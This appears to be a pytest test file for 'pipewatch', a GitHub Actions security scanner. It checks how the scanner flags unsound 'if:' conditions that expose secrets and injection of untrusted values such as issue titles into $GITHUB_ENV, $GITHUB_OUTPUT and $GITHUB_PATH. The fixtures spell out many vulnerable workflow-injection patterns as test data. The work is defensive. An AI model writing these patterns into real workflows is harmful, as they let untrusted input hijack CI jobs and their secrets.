    assert "unsound if: conditions" in res.stdout
    assert "secret exposure" in res.stdout


# ── PW-I6 second review: hostile chains, unary, parens, bools, values ───────

@pytest.mark.parametrize("op", ["&&", "||"])
def test_hostile_operator_chain_does_not_recurse(op):
    cond = "a" + op * 2000
    assert len(cond) < pipewatch._MAX_CONDITION_CHARS
    # if: and env: values both build and walk the same deep left-leaning tree.
    assert isinstance(
        pipewatch._check_unsound_conditions(
            _cond_wf([{"if": cond, "run": "echo ${{ secrets.X }}"}])), list)
    assert isinstance(
        pipewatch._check_unsound_conditions(
            _cond_wf([{"run": "echo", "env": {"X": cond}}])), list)


def test_hostile_always_chain_does_not_recurse():
    cond = "always()" + "&&" * 1000
    findings = _cond_findings([{"if": cond, "run": "echo ${{ secrets.X }}"}])
    assert len(findings) == 1


def test_unary_not_keeps_left_operand_for_ternary():
    findings = _cond_findings([{"if": "a && b || !c", "run": "echo hi"}])
    assert len(findings) == 1
    assert "ternary" in findings[0]["evidence"]


def test_realistic_unary_cancelled_keeps_both_reasons():
    findings = _cond_findings([{
        "if": "contains(github.head_ref, 'x') && github.ref == 'r' "
              "|| !cancelled()",
        "run": "echo ${{ secrets.X }}"}])
    assert len(findings) == 1
    assert "ternary" in findings[0]["evidence"]
    assert "always" in findings[0]["evidence"]


@pytest.mark.parametrize("cond, flagged", [
    ("!!cancelled()", False),
    ("!!always()", True),
])
def test_double_negation_after_failure(cond, flagged):
    findings = _cond_findings([{
        "if": cond, "run": "echo ${{ secrets.X }}"}])
    assert bool(findings) is flagged, cond


def test_parenthesized_always_false_not_after_failure():
    assert _cond_findings([{
        "if": "(always() == false)",
        "run": "echo ${{ secrets.X }}"}]) == []


def test_parenthesized_cancelled_false_is_after_failure():
    findings = _cond_findings([{
        "if": "(cancelled() == false)",
        "run": "echo ${{ secrets.X }}"}])
    assert len(findings) == 1


def test_parenthesized_literals_are_not_a_ternary():
    assert _cond_findings([{
        "if": "('x') && ('y') || ('z')", "run": "echo hi"}]) == []


def test_boolean_true_if_is_after_failure_capable():
    findings = _cond_findings([{
        "if": True, "run": "echo ${{ secrets.X }}"}])
    assert len(findings) == 1
    assert _cond_findings([{"if": False, "run": "echo ${{ secrets.X }}"}]) == []


def test_env_ternary_condition_only_secret_not_flagged():
    # The secret is only the condition; the fallback selects plain strings.
    assert _cond_findings([{
        "run": "echo",
        "env": {"X": "${{ secrets.COND && 'a' || 'b' }}"}}]) == []


def test_env_ternary_fallback_secret_flagged():
    findings = _cond_findings([{
        "run": "echo",
        "env": {"X": "${{ inputs.p && 'a' || secrets.B }}"}}])
    assert len(findings) == 1
    assert "ternary-value:step env X" in findings[0]["evidence"]


@pytest.mark.parametrize("cond", [
    "contains(github [ 'head_ref' ], 'x')",
    "contains(github . head_ref, 'x')",
])
def test_spaced_context_access_is_normalized(cond):
    findings = _cond_findings(
        [{"if": cond, "run": "echo ${{ secrets.X }}"}],
        permissions={"contents": "write"})
    assert len(findings) == 1, cond
    assert "substring:github.head_ref" in findings[0]["evidence"], cond


def test_strip_outer_parens_deep_nesting():
    text = "(" * 2035 + "always()" + ")" * 2035
    assert pipewatch._strip_outer_parens(text) == "always()"


# ── PW-I6 third review: parenthesized ternaries, spaced calls, numeric if ────

@pytest.mark.parametrize("cond", [
    "(a && b || c)",
    "d && (a && b || c)",
    "(a && b || c) && d",
    "((a && b || c))",
])
def test_parenthesized_ternary_forms_flagged(cond):
    findings = _cond_findings([{"if": cond, "run": "echo hi"}])
    assert len(findings) == 1, cond
    assert "ternary" in findings[0]["evidence"], cond


def test_parenthesized_ternary_in_env_value_flagged():
    findings = _cond_findings([{
        "run": "echo",
        "env": {"A": "${{ (inputs.p && 'a' || secrets.B) }}"}}])
    assert len(findings) == 1
    assert "ternary-value:step env A" in findings[0]["evidence"]


def test_negated_spaced_always_is_not_after_failure():
    # always ( ) is true, so !(always()) is false at after-failure time.
    assert _cond_findings([{
        "if": "! ( always ( ) )",
        "run": "echo ${{ secrets.X }}"}]) == []


@pytest.mark.parametrize("raw, flagged", [(1, True), (0, False), (2.5, True)])
def test_numeric_if_uses_github_truthiness(raw, flagged):
    findings = _cond_findings([{
        "if": raw, "run": "echo ${{ secrets.X }}"}])
    assert bool(findings) is flagged, raw


def test_dynamic_bracket_key_is_a_documented_residual():
    # Not evaluable: github[format('head_ref')] is left unnormalized.
    assert _cond_findings([{
        "if": "contains(github[format('head_ref')], 'x')",
        "run": "echo hi"}]) == []


# ── PW-I7: workflow command file injection ($GITHUB_ENV/$GITHUB_OUTPUT/PATH) ──

def _wcmd_findings(steps=None, *, jobs=None, on="pull_request", path="wf.yml",
                   permissions=None, env=None):
    if jobs is None:
        jobs = {"j": {"runs-on": "ubuntu-latest", "steps": steps or []}}
    doc = {"on": on, "jobs": jobs}
    if permissions is not None:
        doc["permissions"] = permissions
    if env is not None:
        doc["env"] = env
    return pipewatch._check_workflow_command_injection({path: doc})


TITLE = "${{ github.event.issue.title }}"


@pytest.mark.parametrize("run", [
    'echo "X=' + TITLE + '" >> $GITHUB_ENV',
    'echo "X=' + TITLE + '" >> "$GITHUB_ENV"',
    'echo "X=' + TITLE + '" >> ${GITHUB_ENV}',
    'echo "X=' + TITLE + '" | tee -a $GITHUB_ENV',
    'cat > $GITHUB_ENV <<EOF\nX=' + TITLE + '\nEOF',
    'echo "X=' + TITLE + '" >> $env:GITHUB_ENV',       # PowerShell
    'echo "X=' + TITLE + '" >> %GITHUB_ENV%',          # cmd
])
def test_direct_write_to_env_is_high(run):
    findings = _wcmd_findings([{"run": run}])
    assert len(findings) == 1, run
    assert findings[0]["severity"] == "HIGH", run
    assert findings[0]["category"] == "script-injection", run
    assert "github.event.issue.title" in findings[0]["evidence"], run


def test_direct_write_to_path_is_high():
    findings = _wcmd_findings([{"run": 'echo "pwn" >> $GITHUB_PATH' + "  # " + TITLE}])
    # A comment is stripped: no expression, no finding.
    assert findings == []
    findings = _wcmd_findings([{"run": 'echo "' + TITLE + '" >> $GITHUB_PATH'}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"
    assert "$GITHUB_PATH" in findings[0]["title"]


def test_direct_output_without_privileged_consumer_is_medium():
    findings = _wcmd_findings([{"run": 'echo "version=' + TITLE + '" >> $GITHUB_OUTPUT'}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"
    assert "outputs=['version']" in findings[0]["evidence"]


def test_direct_output_with_privileged_consumer_is_high():
    jobs = {
        "build": {"runs-on": "ubuntu-latest", "steps": [
            {"id": "meta",
             "run": 'echo "version=' + TITLE + '" >> $GITHUB_OUTPUT'}]},
        "deploy": {"needs": "build", "environment": "production",
                   "runs-on": "ubuntu-latest",
                   "steps": [{"run": 'echo "${{ needs.build.outputs.version }}"'}]},
    }
    findings = _wcmd_findings(jobs=jobs)
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"
    assert "privileged consumer" in findings[0]["evidence"]
    assert "environment-gated job" in findings[0]["evidence"]


def test_output_remapped_through_job_outputs_is_high():
    jobs = {
        "build": {"runs-on": "ubuntu-latest",
                  "outputs": {"ver": "${{ steps.meta.outputs.version }}"},
                  "steps": [{"id": "meta",
                             "run": 'echo "version=' + TITLE + '" >> $GITHUB_OUTPUT'}]},
        "publish": {"needs": "build", "permissions": {"contents": "write"},
                    "runs-on": "ubuntu-latest",
                    "steps": [{"run": 'echo "${{ needs.build.outputs.ver }}"'}]},
    }
    findings = _wcmd_findings(jobs=jobs)
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"
    assert "job has write permissions" in findings[0]["evidence"]


def test_output_consumer_step_privilege_is_seen():
    jobs = {"build": {"runs-on": "ubuntu-latest", "steps": [
        {"id": "meta",
         "run": 'echo "version=' + TITLE + '" >> $GITHUB_OUTPUT'},
        {"name": "publish release",
         "run": 'echo "${{ steps.meta.outputs.version }}"'}]}}
    findings = _wcmd_findings(jobs=jobs)
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"
    assert "publish release" in findings[0]["evidence"]


def test_unprivileged_output_consumer_stays_medium():
    jobs = {
        "build": {"runs-on": "ubuntu-latest", "steps": [
            {"id": "meta",
             "run": 'echo "version=' + TITLE + '" >> $GITHUB_OUTPUT'}]},
        "report": {"needs": "build", "runs-on": "ubuntu-latest",
                   "steps": [{"run": 'echo "${{ needs.build.outputs.version }}"'}]},
    }
    findings = _wcmd_findings(jobs=jobs)
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"


def test_constant_output_consumed_by_privileged_job_is_not_flagged():
    jobs = {
        "build": {"runs-on": "ubuntu-latest", "steps": [
            {"id": "meta", "run": 'echo "version=1" >> $GITHUB_OUTPUT'}]},
        "deploy": {"needs": "build", "environment": "production",
                   "runs-on": "ubuntu-latest",
                   "steps": [{"run": 'echo "${{ needs.build.outputs.version }}"'}]},
    }
    assert _wcmd_findings(jobs=jobs) == []


def test_env_indirect_is_medium():
    findings = _wcmd_findings([{
        "run": 'echo "X=$T" >> $GITHUB_ENV',
        "env": {"T": TITLE}}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"
    assert "indirect:T" in findings[0]["evidence"]
    assert "github.event.issue.title" in findings[0]["evidence"]


def test_in_run_assignment_indirect_is_medium():
    findings = _wcmd_findings([{
        "run": 'T="' + TITLE + '"\necho "X=$T" >> $GITHUB_ENV'}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"
    assert "indirect:T" in findings[0]["evidence"]


def test_env_context_indirect_is_medium():
    findings = _wcmd_findings([{
        "run": 'echo "X=${{ env.T }}" >> $GITHUB_ENV',
        "env": {"T": TITLE}}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"
    assert "indirect:T" in findings[0]["evidence"]


def test_direct_and_indirect_merge_into_one_finding():
    findings = _wcmd_findings([{
        "run": 'echo "X=' + TITLE + ' $T" >> $GITHUB_ENV',
        "env": {"T": "${{ github.head_ref }}"}}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"
    evidence = findings[0]["evidence"]
    assert evidence.count("direct:github.event.issue.title") == 1
    assert evidence.count("indirect:T") == 1


def test_repeated_write_merges_into_one_finding():
    line = 'echo "X=' + TITLE + '" >> $GITHUB_ENV'
    findings = _wcmd_findings([{"run": line + "\n" + line}])
    assert len(findings) == 1
    assert findings[0]["evidence"].count("direct:github.event.issue.title") == 1


def test_env_and_output_are_separate_vectors_in_target_order():
    run = "\n".join([
        'echo "P=${{ github.head_ref }}" >> $GITHUB_PATH',
        'echo "X=${{ github.head_ref }}" >> $GITHUB_ENV',
        'echo "O=${{ github.head_ref }}" >> $GITHUB_OUTPUT',
    ])
    findings = _wcmd_findings([{"run": run}])
    assert [f["id"] for f in findings] == [
        "PW-WCMD-001", "PW-WCMD-002", "PW-WCMD-003"]
    assert [f["evidence"].split("target=")[1].split(" ")[0]
            for f in findings] == ["$GITHUB_ENV", "$GITHUB_OUTPUT", "$GITHUB_PATH"]


def test_safe_heredoc_not_flagged():
    run = ('DELIM=$(openssl rand -hex 16)\n'
           'cat >> "$GITHUB_ENV" <<EOF_SENTINEL\nX=1\nEOF_SENTINEL')
    assert _wcmd_findings([{"run": run}]) == []


def test_quoted_heredoc_shell_var_is_not_expanded():
    # A quoted delimiter means the shell writes $T literally -- no injection.
    findings = _wcmd_findings([{
        "run": "cat >> $GITHUB_ENV <<'EOF'\nX=$T\nEOF",
        "env": {"T": TITLE}}])
    assert findings == []


def test_heredoc_with_direct_expression_is_high():
    run = "cat >> $GITHUB_ENV <<EOF\nX=" + TITLE + "\nEOF"
    findings = _wcmd_findings([{"run": run}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"


def test_unquoted_heredoc_tainted_var_is_medium():
    findings = _wcmd_findings([{
        "run": "cat >> $GITHUB_ENV <<EOF\nX=$T\nEOF",
        "env": {"T": TITLE}}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"
    assert "indirect:T" in findings[0]["evidence"]


def test_step_summary_is_not_a_privilege_channel():
    assert _wcmd_findings([{
        "run": 'echo "X=' + TITLE + '" >> $GITHUB_STEP_SUMMARY'}]) == []


def test_reading_a_command_file_is_not_a_write():
    assert _wcmd_findings([{"run": "cat $GITHUB_ENV; echo $GITHUB_OUTPUT"}]) == []


def test_commented_out_write_is_not_flagged():
    assert _wcmd_findings([{
        "run": "# echo \"X=" + TITLE + "\" >> $GITHUB_ENV"}]) == []


def test_safe_context_is_not_flagged():
    assert _wcmd_findings([{
        "run": 'echo "X=${{ github.sha }}" >> $GITHUB_ENV'}]) == []


def test_deprecated_set_env_is_medium():
    findings = _wcmd_findings([{"run": 'echo "::set-env name=X::1"'}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"
    assert "::set-env::" in findings[0]["title"]
    assert "deprecated:env" in findings[0]["evidence"]


def test_deprecated_set_output_is_low():
    findings = _wcmd_findings([{"run": 'echo "::set-output name=x::1"'}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "LOW"
    assert "::set-output::" in findings[0]["title"]


def test_deprecated_set_output_with_privileged_consumer_is_medium():
    jobs = {"build": {"runs-on": "ubuntu-latest", "steps": [
        {"id": "meta", "run": 'echo "::set-output name=version::' + TITLE + '"'},
        {"name": "publish release",
         "run": 'echo "${{ steps.meta.outputs.version }}"'}]}}
    findings = _wcmd_findings(jobs=jobs)
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"
    assert "privileged consumer" in findings[0]["evidence"]


def test_wcmd_finding_native_fields_and_location():
    findings = _wcmd_findings([{"run": 'echo "X=' + TITLE + '" >> $GITHUB_ENV'}])
    f = findings[0]
    assert f["location"] == "wf.yml::j::step[0]"
    assert f["workflow"] == "wf.yml"
    assert f["step"] == "j::step[0]"


def test_wcmd_deterministic_ordering():
    docs = {
        "z.yml": {"on": "pull_request", "jobs": {"b": {"steps": [
            {"run": 'echo "X=' + TITLE + '" >> $GITHUB_ENV'}]}}},
        "a.yml": {"on": "pull_request", "jobs": {"a": {"steps": [
            {"run": 'echo "X=${{ github.head_ref }}" >> $GITHUB_ENV'}]}}},
    }
    forward = pipewatch._check_workflow_command_injection(docs)
    backward = pipewatch._check_workflow_command_injection(
        dict(reversed(list(docs.items()))))
    assert [(f["id"], f["title"], f["evidence"]) for f in forward] == \
        [(f["id"], f["title"], f["evidence"]) for f in backward]
    assert [f["id"] for f in forward] == [
        f"PW-WCMD-{i:03d}" for i in range(1, len(forward) + 1)]
    assert forward[0]["location"].startswith("a.yml")


def test_wcmd_findings_cap():
    cap = pipewatch._MAX_WCMD_FINDINGS
    steps = [{"run": 'echo "X' + str(i) + '=' + TITLE + '" >> $GITHUB_ENV'}
             for i in range(cap + 1)]
    findings = _wcmd_findings(steps)
    assert len(findings) == cap
    assert f"finding cap {cap}" in findings[-1]["evidence"]


def test_wcmd_hostile_input_is_bounded():
    run = ("echo x >> $GITHUB_ENV\n" * 300
           + "echo " + TITLE * 500
           + "\ncat >> $GITHUB_ENV <<'EOF'\n" + TITLE * 100)
    findings = _wcmd_findings([{"run": run}])
    assert len(findings) <= pipewatch._MAX_WCMD_FINDINGS
    for finding in findings:
        assert len(finding["evidence"]) < 1500
        assert len(finding["description"]) <= pipewatch._MAX_WCMD_TEXT_CHARS


def test_wcmd_and_pw09_coexist_without_repeated_reasons():
    # Distinct sinks: PW-09 owns the run: interpolation, PW-WCMD the write.
    # Each family reports its fact once; PW-WCMD does not restate it twice.
    docs = _job_wf({"steps": [{"run": 'echo "X=' + TITLE + '" >> $GITHUB_ENV'}]})
    assert len(pipewatch._check_script_injection(docs)) == 1
    wcmd = pipewatch._check_workflow_command_injection(docs)
    assert len(wcmd) == 1
    assert wcmd[0]["category"] == "script-injection"
    assert wcmd[0]["evidence"].count("github.event.issue.title") == 1


def test_deprecated_set_env_with_untrusted_value_stays_medium():
    findings = _wcmd_findings([{
        "run": 'echo "::set-env name=X::' + TITLE + '"'}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"
    assert "direct:github.event.issue.title" in findings[0]["evidence"]


# ── PW-I7 review follow-up: linear scanning, heredoc ownership, shell edges ──

def test_wcmd_megabyte_redirect_spam_is_bounded(monkeypatch):
    import time
    # Worst shape for a per-match prefix rescan: every token redirects into
    # $GITHUB_ENV, all on one 1 MiB line.
    run = ">> $GITHUB_ENV " * (1_048_576 // 16)
    calls = []
    original = pipewatch._dangerous_contexts

    def counting(text):
        calls.append(len(text))
        return original(text)

    monkeypatch.setattr(pipewatch, "_dangerous_contexts", counting)
    started = time.monotonic()
    findings = _wcmd_findings([{"run": run}])
    elapsed = time.monotonic() - started
    assert elapsed < 1.0, elapsed
    # Work counter: one context scan per capped write, not per target ref.
    assert len(calls) <= pipewatch._MAX_WCMD_WRITES_PER_GROUP
    assert len(findings) <= 1


def test_wcmd_megabyte_ref_spam_is_bounded():
    import time
    run = "$GITHUB_ENV " * (1_048_576 // 13)
    started = time.monotonic()
    assert _wcmd_findings([{"run": run}]) == []
    assert time.monotonic() - started < 1.0


def test_heredoc_body_is_not_attached_to_another_output_write():
    run = 'echo "v=1" >> $GITHUB_OUTPUT && cat <<EOF\n' + TITLE + "\nEOF"
    assert _wcmd_findings([{"run": run}]) == []


def test_heredoc_body_is_not_attached_to_another_env_write():
    run = 'echo "X=1" >> $GITHUB_ENV && cat <<EOF\n' + TITLE + "\nEOF"
    assert _wcmd_findings([{"run": run}]) == []


def test_heredoc_body_is_attached_to_its_own_write():
    findings = _wcmd_findings([
        {"run": "cat >> $GITHUB_ENV <<EOF\nX=" + TITLE + "\nEOF"}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"


@pytest.mark.parametrize("run", [
    'echo >> $GITHUB_ENV "X=' + TITLE + '"',
    'tee -a $GITHUB_ENV <<< "' + TITLE + '"',
])
def test_value_after_the_redirect_target_is_scanned(run):
    findings = _wcmd_findings([{"run": run}])
    assert findings, run
    assert findings[0]["severity"] == "HIGH", run


def test_backslash_continuation_value_is_scanned():
    run = 'echo "X=' + TITLE + '" \\\n  >> $GITHUB_ENV'
    findings = _wcmd_findings([{"run": run}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"


def test_brace_group_redirect_value_is_scanned():
    findings = _wcmd_findings([
        {"run": '{ echo "X=' + TITLE + '"; } >> $GITHUB_ENV'}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"


def test_multiline_brace_group_redirect_value_is_scanned():
    findings = _wcmd_findings([
        {"run": '{\n  echo "X=' + TITLE + '"\n} >> $GITHUB_ENV'}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"


def test_single_quoted_shell_var_does_not_expand():
    assert _wcmd_findings([{
        "run": "echo 'X=$T' >> $GITHUB_ENV",
        "env": {"T": TITLE}}]) == []


def test_double_quoted_shell_var_still_expands():
    findings = _wcmd_findings([{
        "run": 'echo "X=$T" >> $GITHUB_ENV',
        "env": {"T": TITLE}}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"


def test_env_dot_text_outside_an_expression_is_not_tainted():
    assert _wcmd_findings([{
        "run": 'echo "env.T" >> $GITHUB_ENV',
        "env": {"T": TITLE}}]) == []


def test_reassignment_to_a_safe_value_clears_taint():
    run = ('T="' + TITLE + '"\n'
           'T="safe"\n'
           'echo "X=$T" >> $GITHUB_ENV')
    assert _wcmd_findings([{"run": run}]) == []


def test_reassignment_from_a_tainted_value_re_taints():
    run = ('T="safe"\n'
           'U="' + TITLE + '"\n'
           'T=$U\n'
           'echo "X=$T" >> $GITHUB_ENV')
    findings = _wcmd_findings([{"run": run}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"


@pytest.mark.parametrize("run", [
    'echo "X=' + TITLE + '" >> $GITHUB_ENV.tmp',
    'echo "X=' + TITLE + '" >> "${GITHUB_ENV}.tmp"',
    'echo "X=' + TITLE + '" >> $GITHUB_ENV/extra',
])
def test_command_file_path_suffix_is_a_different_file(run):
    assert _wcmd_findings([{"run": run}]) == [], run


def test_job_display_name_grants_output_consumer_privilege():
    jobs = {
        "build": {"runs-on": "ubuntu-latest", "steps": [
            {"id": "meta",
             "run": 'echo "version=' + TITLE + '" >> $GITHUB_OUTPUT'}]},
        "ship": {"name": "Deploy to production", "needs": "build",
                 "runs-on": "ubuntu-latest",
                 "steps": [{"run": 'echo "${{ needs.build.outputs.version }}"'}]},
    }
    findings = _wcmd_findings(jobs=jobs)
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"
    assert "Deploy to production" in findings[0]["evidence"]


def test_printf_newline_output_names_are_split():
    run = 'printf "ver1=1\\nver2=' + TITLE + '\\n" >> $GITHUB_OUTPUT'
    findings = _wcmd_findings([{"run": run}])
    assert len(findings) == 1
    assert "ver1" in findings[0]["evidence"]
    assert "ver2" in findings[0]["evidence"]


def test_documented_random_delimiter_multiline_pattern_is_safe():
    # GitHub's documented safe form: the random delimiter contains any
    # newline in the expanded value, so $TITLE is not an injection.
    run = ('DELIMITER=$(openssl rand -hex 16)\n'
           '{\n'
           '  echo "TITLE<<$DELIMITER"\n'
           '  echo "$TITLE"\n'
           '  echo "$DELIMITER"\n'
           '} >> "$GITHUB_ENV"')
    assert _wcmd_findings([{"run": run, "env": {"TITLE": TITLE}}]) == []


def test_constant_delimiter_multiline_pattern_is_still_medium():
    # A constant delimiter can be typed into the value, so it is not a safe
    # containment -- the documented advice requires a random one.
    run = ('{\n'
           '  echo "TITLE<<EOF"\n'
           '  echo "$TITLE"\n'
           '  echo "EOF"\n'
           '} >> "$GITHUB_ENV"')
    findings = _wcmd_findings([{"run": run, "env": {"TITLE": TITLE}}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"
